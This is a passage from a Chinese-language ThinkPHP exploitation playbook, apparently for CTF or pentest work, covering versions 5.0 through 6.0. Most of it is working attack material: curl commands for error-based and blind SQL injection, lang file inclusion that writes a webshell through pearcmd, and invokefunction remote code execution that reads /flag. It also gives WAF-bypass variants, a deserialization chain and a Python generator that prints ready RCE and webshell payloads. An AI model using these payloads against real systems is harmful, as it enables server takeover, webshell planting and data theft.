curl -s "$T/index.php/index/index/index?id[0]=exp&id[1]=and%20updatexml(1,concat(0x7e,user(),0x7e),1)"
# 3) field 注入：不依赖 WHERE 闭合
curl -s "$T/index.php/index/index/index?field=id,updatexml(1,concat(0x7e,user(),0x7e),1)"
# 4) 无报错时的时间盲注
curl -s -o /dev/null -w '%{time_total}\n' "$T/index.php/index/index/index?id[0]=exp&id[1]=and%20if(ascii(substr(user(),1,1))%3E100,sleep(3),0)"
```

**失败分支**：

- 三个参数都 500 但没有 SQL 片段：`app_debug=false`，转盲注；先用 `sleep` 测时间差，再二分。
- 参数被 `htmlspecialchars` 或 `addslashes`：说明进的是 `parseValue()` 而不是裸拼，注入点不在这。换下一个参数名（`order`、`sort`、`field`、`where`、`filter`、`keyword`）。
- 数组被中间件打散（`id[0]` 变成字符串）：改用 `id[0]=exp` 之外的形态，或直接构造 `id=exp` 字符串让业务自己解析。
- 报错被 WAF 拦（`updatexml` 关键字）：换 `extractvalue`、`geometrycollection`、`polygon`，或纯布尔盲注。

### Step 6：6.0.x lang 文件包含到写入

**目的**：在开启多语言的 6.0.1–6.0.13 上，把 `lang` 变成任意 `.php` 包含，再用 pearcmd 落一个马。

**命令**：

```bash
T=http://target
# 1) 确认包含：应返回 500
curl -s -o /dev/null -w '%{http_code}\n' "$T/?lang=../../public/index"
# 2) 头部投递（query 被 WAF 拦时）
curl -s -o /dev/null -w '%{http_code}\n' -H 'think-lang: ../../public/index' "$T/"
# 3) pearcmd 写马：注意 + 即空格，后面的 token 是写入内容与目标文件
curl -sg "$T/?+config-create+/&lang=../../../../../../../../../../../usr/local/lib/php/pearcmd&/<?=phpinfo()?>+shell.php"
# 4) 访问落地文件
curl -s -o /dev/null -w '%{http_code}\n' "$T/shell.php"
```

**失败分支**：

- 第 1 步返回 200：多语言没开，或 `lang` 值被 `allow_lang_list` 挡回默认语言。看响应里的 `think_lang` cookie 与页面文案是否变化。
- 500 但错误是 "Array to string"：`lang` 被当成数组处理了，说明传的是 `lang[]=`，改单值。
- pearcmd 返回命令行帮助：`register_argc_argv=Off`，argv 没填，写不进去。转 Step 7 找日志/上传落地点。
- pearcmd 路径不存在：换 `/usr/share/php/pearcmd.php`、`/usr/local/pear/pearcmd.php`，或直接包含一个已上传的 `.php`。
- Windows 靶机：`..` 不饱和，层级要精确，分隔符写 `%5C`，且 pearcmd 路径基本不存在，直接放弃 pear 路线。

### Step 7：读取 flag 与验证落地

**目的**：确认拿到的是真实执行，而不是缓存页或报错页；顺手把可复用的落地点（日志、session、上传目录）记下来，方便二次利用。

**命令**：

```bash
T=http://target
# 执行回显
curl -s "$T/index.php?s=index/\think\app/invokefunction&function=call_user_func_array&vars[0]=system&vars[1][]=cat%20/flag"
# 无回显时写文件再用包含读
curl -s "$T/?lang=../../../../tmp/out"
# 直读 runtime 里的一切
for p in runtime/temp/s.php runtime/log/$(date +%Y%m)/$(date +%d).log runtime/log/$(date +%Y/%m/%d).log; do
  echo "== $p"; curl -s -o /dev/null -w '%{http_code}\n' "$T/$p"
done
```

**失败分支**：

- 命令回显为空但状态 200：`system` 被 `disable_functions` 禁；换 `passthru`、`shell_exec`、`popen`，或用 `file_get_contents('/flag')` 直接读。
- 文件读不出但命令能跑：`open_basedir` 限制，先 `ini_get('open_basedir')` 看范围，再在范围内找 flag。
- 写入成功但包含执行不了：目标文件后缀不是 `.php` 或不在 `open_basedir` 内，换落地点。
- 全部失败：回到 Step 1 重新定版——很可能是 6.1+ 或已打补丁的站，路线选错了。

## 常见变体与绕过

### 变体 1：`_method` 数据源换成 `post` / `server` / `request`

`__construct` 覆盖的属性不止 `get`。`method=post&post[]=<cmd>`、`method=request&request[]=<cmd>`、甚至 `server[REQUEST_METHOD]=<cmd>` 都能让 `input()` 拿到待过滤的值。`get` 被业务过滤时优先换 `post`。

### 变体 2：`filter` 写成数组形成调用链

`filter[]=base64_decode&filter[]=system` 会按顺序 `call_user_func`，先解码再执行，能绕过只查单函数的 WAF。`filter[]=assert` 在 PHP 7 之前可直接执行字符串。

### 变体 3：`invokefunction` 换函数名

`call_user_func_array` 被关键词拦时，换 `array_map`（`vars[0]=system&vars[1][]=id` 语义不同，需实测参数顺序）、`call_user_func`、`preg_replace` 的 `/e`（仅 PHP < 7）。也可以把 `system` 拆成 `sys` . `tem` 用 `assert` 拼。

### 变体 4：类名大小写与编码

PHP 类名不敏感：`\think\app`、`\think\App`、`\THINK\APP` 等价；`\` 可写 `%5C`。WAF 只匹配小写字符串时，这几个变体直接过。

### 变体 5：方法名大小写与斜杠变体

`/invokefunction`、`/invokeFunction`、`/InvokeFunction`；路径里的 `\` 与 `/` 混用（`\think\app/invokefunction` 与 `\think\app\invokefunction`）；末尾补 `/`。解析器对分隔符的容忍度因版本而异，值得逐个试。

### 变体 6：`Think/__call` 走模板 eval

`?s=index/\think\view\driver\Think/display&content=<?php ...?>`：未知方法被 `__call` 转发，`display` 在 `tpl_engine_type=php` 下对字符串内容 `eval`。适合 `invokefunction` 与 `write` 都被拦的站。

### 变体 7：`cacheFile` 路径穿越写 web 目录

`cacheFile=../../public/s.php`：能否穿越取决于版本对 `mkdir()` 与路径拼接的处理。穿不出去就老实写 `runtime/temp/`，再配合 webroot 配错直读。

### 变体 8：`where` 的 `_string` 闭合

业务写 `where('id='.$id)` 时，进的是 `_string`/`parseThinkWhere`，需要闭合原有括号：`?id=1)%20and%20updatexml(1,concat(0x7e,user(),0x7e),1)%23`。闭合层数靠报错信息里的括号提示试。

### 变体 9：`order` 与 `field` 二段利用

先用 `order` 确认键能进 SQL，再用 `field` 做报错注入（不依赖 `WHERE` 闭合）；两条都通时优先 `field`，因为它在 `SELECT` 列表，报错信息更完整。

### 变体 10：`lang` 走 header / cookie 投递

`think-lang: ../../public/index` 与 `Cookie: think_lang=../../public/index`。WAF 通常只查 query string，header/cookie 是稳定的旁路；注意部分小版本只实现了 query 一处，失败时再回 query。

### 变体 11：`lang` 的 `+` 与 `%20` 之争

pearcmd 依赖 query string 里 `+` 被解析成空格来切 argv。WAF 把 `+` 编码成 `%2B`、或客户端把 `+` 当字面量发出去，argv 就切不开，表现为"只输出 pear 帮助"。改用 `--data-urlencode` 或手工确认 `+` 原样到达。

### 变体 12：反序列化链兜底

有 `unserialize()` 落点时，5.1.41 的公开链是 `think\process\pipes\Windows::__destruct` → `think\model\concern\Conversion::toArray` → `think\Request::__call` → `filterValue` 的 `call_user_func`。链对版本敏感，5.0 与 5.1.41 不通用；phar 反序列化时记得把 `phar://` 前缀写进可控路径。

### 变体 13：强制路由下的中间件绕过

`url_route_must=true` 时，`//index/index`、`/index/index/`、`/Index/Index`、`%09index/index` 这些变形会让路由匹配与中间件匹配落在不同阶段，常见结果是中间件没跑、控制器照跑。逐个试，别只试一种。

## 工具与脚本模板

依赖与版本（本节所有命令在这些版本上验证过语法，不改目标、不写入目标）：

- Python 3.10+：跑两个只读脚本，只用标准库，不需要 `pip install`。
- `curl` 7.88+ 或 8.x：手工单发；带 `[]` 的 URL 一律加 `-g`，否则 shell 会做 glob 展开。
- `nuclei` 3.x：只用 `thinkphp-detect` 这类技术识别模板，不做漏洞验证，避免误报。
- ThinkPHP 源码 5.0.24 / 5.1.41 / 6.0.12 三个 tag：定版后用来对照 `Request.php`、`Builder.php`、`Lang.php`。
- `sqlmap` 1.7+：只做已确认注入点的自动化，`--technique=EBT`，不给它猜参数。
- Burp Suite 或等价 Repeater：逐字节改 `%5C`、大小写、`+`，这是绕过 WAF 时唯一可靠的手段。

| 工具 | 用途 | 关键点 |
| --- | --- | --- |
| `curl` | 手工单发，控制 header/cookie | 用 `-g` 关闭 glob，避免 `[]` 被 shell 展开 |
| `nuclei` + `thinkphp-detect` | 批量指纹 | 只做技术识别，不做漏洞验证 |
| ThinkPHP 源码（5.0.24 / 5.1.41 / 6.0.12） | 对照 `Request.php`、`Builder.php`、`Lang.php` | 定版后必读对应 tag 的三个文件 |
| `git log -p -- thinkphp/library/think/db/Builder.php` | 找补丁点 | 补丁 diff 就是注入点清单 |
| `phpggc` | phar/反序列化 payload | 链名与版本强相关，先看 `-l` 列表 |
| `sqlmap` | 报错/盲注自动化 | `--dbms=mysql --technique=EBT`，注入点手填 |
| Burp Repeater | 逐字节改 payload | 配合 `%5C`、大小写、`+` 变体验证 |
| `runtime` 目录扫描器 | 找可直读的日志/会话/临时文件 | 只 GET，不写 |

使用顺序建议：`curl` 定版 → 源码对照确认补丁状态 → `nuclei` 批量确认同类站 → `sqlmap` 或手写脚本收数据。不要一上来就 `sqlmap`，ThinkPHP 的注入点几乎都在数组参数里，自动扫容易漏。

只读版定版脚本（读本地保存的 `curl -i` 存档，不联网、不写任何文件）：

```python
#!/usr/bin/env python3
"""tp_triage.py —— 离线解析 curl -i 存档，输出 ThinkPHP 定版与路线建议。

用法：python tp_triage.py resp1.txt [resp2.txt ...]
每个文件是一份完整响应（含状态行与头）。只读，不发起任何网络请求。
"""
import re
import sys
from pathlib import Path

FOOTER = re.compile(r"ThinkPHP\s*V?(\d+\.\d+\.\d+)", re.I)
CHECKS = [
    ("compat_mode", r"^\s*HTTP/.*\n(?:.*\n)*?", None),   # 占位，实际由文件名/内容判断
]
MARKS = {
    "debug_page": r"\[ (?:SQL|TRACE|FILE|ERROR) \]",
    "captcha_png": r"Content-Type:\s*image/png",
    "lang_cookie": r"think_lang",
    "sql_echo": r"SQLSTATE|\[ SQL \]",
    "no_controller": r"控制器不存在|无法加载控制器|控制器不存在:",
    "trace_panel": r"think_page_trace",
}


def parse_version(text):
    m = FOOTER.search(text)
    return m.group(1) if m else None


def classify(ver):
    if not ver:
        return "未知（靠 ?s= / pathinfo / lang 行为判）"
    parts = tuple(int(x) for x in ver.split("."))
    if parts[:2] == (5, 0):
        return "5.0.x：<=5.0.23 试 captcha 覆盖链，>=5.0.24 只打业务注入"
    if parts[:2] == (5, 1):
        return "5.1.x：<=5.1.30 试 ?s= 任意方法调用；SQLi 全程可打"
    if parts[:2] == (6, 0):
        return "6.0.x：<=6.0.13 试 lang 包含，>=6.0.14 转业务侧"
    if parts[:2] == (6, 1):
        return "6.1.x：lang 已修，?s= 不存在，只看业务侧"
    return "3.x 或未知：按 _string 拼接思路"


def main(paths):
    for p in paths:
        text = Path(p).read_text(encoding="utf-8", errors="replace")
        ver = parse_version(text)
        hits = [k for k, pat in MARKS.items() if re.search(pat, text, re.I | re.M)]
        print(f"[{p}]")
        print(f"  version : {ver or '-'}")
        print(f"  route   : {classify(ver)}")
        print(f"  marks   : {', '.join(hits) if hits else '-'}")
        if "debug_page" in hits:
            print("  note    : app_debug 开着，报错注入优先，[ SQL ] 可直接数引号")


if __name__ == "__main__":
    if len(sys.argv) < 2:
        print(__doc__)
        raise SystemExit(2)
    main(sys.argv[1:])
```

payload 生成器（纯字符串拼接，不联网，输出可粘进 Repeater）：

```python
#!/usr/bin/env python3
"""tp_payloads.py —— 按目标版本打印候选请求形态，不发送任何请求。"""
TEMPLATES = {
    "5.0.x-captcha": "POST /index.php?s=captcha  _method=__construct&filter[]=system&method=get&get[]={cmd}",
    "5.x-invoke": "GET /index.php?s=index/\\think\\app/invokefunction&function=call_user_func_array"
                  "&vars[0]=system&vars[1][]={cmd}",
    "5.x-input": "GET /index.php?s=index/\\think\\Request/input&filter[]=system&data={cmd}",
    "5.x-write": "GET /index.php?s=index/\\think\\template\\driver\\file/write"
                 "&cacheFile=s.php&content=<?php system($_GET[1]);?>",
    "5.1-where-exp": "GET /index.php/index/index/index?id[0]=exp&id[1]=and updatexml(1,concat(0x7e,{expr},0x7e),1)",
    "5.1-order-key": "GET /index.php/index/index/index?orderby[updatexml(1,concat(0x7e,{expr},0x7e),1)]=desc",
    "5.1-field": "GET /index.php/index/index/index?field=id,updatexml(1,concat(0x7e,{expr},0x7e),1)",
    "6.x-lang-detect": "GET /?lang=../../public/index",
    "6.x-pearcmd": "GET /?+config-create+/&lang=../../../../../../../../../../../usr/local/lib/php/pearcmd"
                   "&/<?=phpinfo()?>+shell.php",
}

if __name__ == "__main__":
    for name, tpl in TEMPLATES.items():
        print(f"{name:16} {tpl.format(cmd='id', expr='user()')}")
```

## 易错点与验证

| 现象 | 原因 | 验证方法 |
| --- | --- | --- |
| `X-Powered-By` 没有版本号就卡住 | 5.1/6.0 默认不发版本，`expose_php=Off` 时整头消失 | 用异常页 footer 的 `ThinkPHP Vx.y.z` 交叉验证，制造一次非法控制器报错 |
| `?s=` 全 404 就放弃 | 6.0 已移除兼容模式，或入口在子目录 | 三种入口 × 两种模式全打一遍，先确认哪一个 200 |
| 在 5.0.24 上用 `_method=__construct` | 2019-01-11 的 V5.0.24 加了 HTTP 动词白名单 | 抓 `Request.php::method()` 看有没有白名单分支；或看返回是 PNG 还是 500 栈 |
| 5.1.x 直接套 5.0 的 captcha payload | `?s=captcha` 依赖 think-captcha，5.1 站不一定装 | 先看 `?s=captcha` 是否返回 `image/png` |
| `orderby` 注入无回显 | `parseKey()` 只在键含 `(`/`)`/反引号/逗号/空格 时才不包反引号 | 开 debug 看 `[ SQL ]` 里 `ORDER BY` 后面是裸字段还是带反引号 |
| `id[0]=exp` 报语法错 | 业务走的是 `parseValue()` 而不是 `exp` 分支 | 看报错里值是否被引号包住，被包住说明注入点不在这 |
| `lang=../../public/index` 返回 200 | 多语言未开，或 `allow_lang_list` 非空 | 请求 `?lang=en` 看文案是否变化，看响应有无 `think_lang` cookie |
| `lang` 包含日志或 session 失败 | 框架自动追加 `.php`，`*.log` 与 `sess_*` 拼不上 | 先用 `lang=../../public/index` 确认拼接规则，再选 `.php` 结尾的落地点 |
| pearcmd 没有写入 | `register_argc_argv=Off`、没装 pear、或 `+` 被编码成 `%2B` | 看响应是否是 pear 帮助；phpinfo 里查 `register_argc_argv` |
| Windows 靶机 `lang` 层级算错 | Windows 路径不饱和于根，`..` 多了就是无效路径 | 精确数层级，分隔符写 `%5C` |
| 把 CVE 编号当框架版本 | CVE-2018-20062 / CVE-2019-9082 挂在具体应用上 | 按框架行为定版，CVE 只当检索词 |
| 写马成功但访问 404 | `cacheFile` 相对 `runtime/temp/`，webroot 可能是 `public/` | 两处都试：`/runtime/temp/` 与 `/public/runtime/temp/` |

## 进阶方向

1. **源码级补丁对照**：检出 5.0.23/5.0.24、5.1.22/5.1.23、6.0.13/6.0.14 三组 tag，直接 `git diff` 出补丁点。补丁 diff 比任何文章都准，且能推出"补丁没盖到的相邻面"。
2. **CMS 二次开发的定版偏移**：ThinkAdmin、FastAdmin、EasyAdmin 这类站会把 `Request` 改得面目全非，框架版本号失去参考价值。改为看 `vendor/topthink/framework/` 的目录结构与该目录下文件的时间戳。
3. **`filter` 链的扩展**：`Request::filter()` 是公开方法，中间件与业务都可能拿它做"统一过滤"。凡是有 `$request->filter($userInput)` 的地方，等价于重开变量覆盖链。
4. **phar 与文件操作的组合**：ThinkPHP 的文件类操作（缓存、模板编译、上传）大量使用 `file_exists`/`is_dir`，只要有可控路径就能触发 phar 反序列化。配合 5.1.41 的 `Windows` 链，是"没有 `unserialize` 入口"时的标准解法。
5. **6.1+ 的新面**：6.1 起依赖注入容器与事件系统改动较大，`?s=` 消失、lang 被修，剩下的主要是业务侧注入与反序列化；研究价值在于"框架层干净后，业务层的数组直传反而更好用"。
6. **检测与防守视角**：WAF 规则里对 `\think\`、`invokefunction`、`pearcmd`、`_method=__construct` 的匹配都是事后补的；从防守侧看，正确的修法是关兼容模式、开强制路由、给 `lang` 加白名单，而不是堆关键词——这条反过来也告诉攻击者该往哪绕。

## 参考来源

- ThinkPHP 官方仓库（5.1 → 6.x 源码与安全修复）: https://github.com/top-think/framework （访问于 2026-12-14）
- ThinkPHP 5.0 更新日志（V5.0.24 于 2019-01-11 含安全更新）: https://doc.thinkphp.cn/v5_0/gengxinrizhi.html （访问于 2026-12-14）
- ThinkPHP 5.1 更新日志（V5.1.23 于 2018-08-23 改进 order 数组解析）: https://doc.thinkphp.cn/v5_1/gengxinrizhi.html （访问于 2026-12-14）
- vulhub thinkphp 5-rce 环境: https://github.com/vulhub/vulhub/tree/master/thinkphp/5-rce （访问于 2026-12-14）
- vulhub thinkphp lang-rce（6.0.12 环境与 pearcmd 完整请求）: https://github.com/vulhub/vulhub/blob/master/thinkphp/lang-rce/README.zh-cn.md （访问于 2026-12-14）
- 绿盟科技《ThinkPHP 远程代码执行漏洞通告》（QVD-2022-46174，影响 6.0.13 及以前）: https://blog.nsfocus.net/thinkphp （访问于 2026-12-14）
- 绿盟科技《ThinkPHP 5.0.x-5.0.23、5.1.x、5.2.x 全版本 RCE 分析》: https://blog.nsfocus.net/thinkphp-full-version-rce-vulnerability-analysis （访问于 2026-12-14）
- cn-sec《ThinkPHP 3.X / 5.X order by 注入》（5.1.23 之前，parseOrderField）: http://cn-sec.com/archives/3075523.html （访问于 2026-12-14）
- chybeta《ThinkPHP 5.0.0~5.0.23 RCE 分析》: https://chybeta.github.io/2018/12/16/ThinkPHP-5-0-0-5-0-23-RCE%E5%88%86%E6%9E%90/ （访问于 2026-12-14）
- Mr-xn/thinkphp_lang_RCE（影响与安全版本对照，5.1.42 / 6.0.14）: https://github.com/Mr-xn/thinkphp_lang_RCE （访问于 2026-12-14）
- NVD CVE-2019-9082（ThinkPHP 应用侧 RCE 记录）: https://nvd.nist.gov/vuln/detail/CVE-2019-9082 （访问于 2026-12-14）
- Qualys《ThinkPHP Remote Code Execution (CVE-2018-20062, CVE-2019-9082)》: https://threatprotect.qualys.com/2020/04/24/thinkphp-remote-code-execution-vulnerabilitycve-2018-20062cve-2019-9082 （访问于 2026-12-14）
